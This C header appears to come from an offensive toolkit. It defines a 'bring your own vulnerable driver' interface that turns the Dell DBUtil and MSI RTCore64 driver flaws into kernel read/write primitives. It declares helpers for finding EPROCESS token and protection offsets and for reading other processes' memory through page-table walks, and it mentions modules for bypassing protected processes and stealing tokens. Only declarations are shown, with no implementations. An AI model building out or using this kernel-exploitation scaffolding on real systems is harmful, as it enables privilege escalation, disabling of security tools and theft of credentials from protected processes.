#ifndef BYOVD_H
#define BYOVD_H

#include <windows.h>

// Kernel R/W primitives obtained through a vulnerable driver.
// Supports multiple driver backends; add new ones by implementing DRIVER_OPS.

typedef struct {
    BOOL  (*init)(void);          // load driver, obtain handle
    BOOL  (*read)(ULONG_PTR addr, PVOID buf, DWORD size);   // kernel VIRTUAL read
    BOOL  (*write)(ULONG_PTR addr, PVOID buf, DWORD size);  // kernel VIRTUAL write
    BOOL  (*read_phys)(ULONG_PTR phys, PVOID buf, DWORD size); // PHYSICAL read (page-walk)
    void  (*cleanup)(void);       // unload driver, remove service
    const char* name;
} DRIVER_OPS;

// Known vulnerable driver backends
extern DRIVER_OPS g_driver_dbutil;    // Dell DBUtil_2_3.sys (CVE-2021-21551)
extern DRIVER_OPS g_driver_rtcore;    // MSI RTCore64.sys (CVE-2019-18845)

// Active driver backend. Set by byovd's PRISM_ENTRY when the operator
// picks a backend (dbutil / rtcore); read by any module that needs
// kernel R/W (ppl_bypass, kernel_token, ...). Defined in kern_helpers.c.
extern DRIVER_OPS* g_active_driver;

// Kernel helpers using the active driver's R/W primitives
ULONG_PTR   kern_get_kernel_base(void);
ULONG_PTR   kern_get_eprocess(DWORD pid);
ULONG_PTR   kern_get_eprocess_token_offset(void);
ULONG_PTR   kern_get_eprocess_activelinks_offset(void);
ULONG_PTR   kern_get_eprocess_pid_offset(void);
ULONG_PTR   kern_get_eprocess_protection_offset(void);
DWORD       kern_get_os_build(void);

// Cross-process usermode read: walk the target's 4-level page tables (DTB from
// EPROCESS+0x28) using the driver's physical read to translate VA->PA, then
// read the physical page. Replaces the broken "swap my CR3 and read" trick
// which never resolved through the target's page tables.
BOOL        kern_read_process_mem(ULONG_PTR target_eprocess, ULONG_PTR va,
                                  PVOID buf, DWORD size);

#endif // BYOVD_H
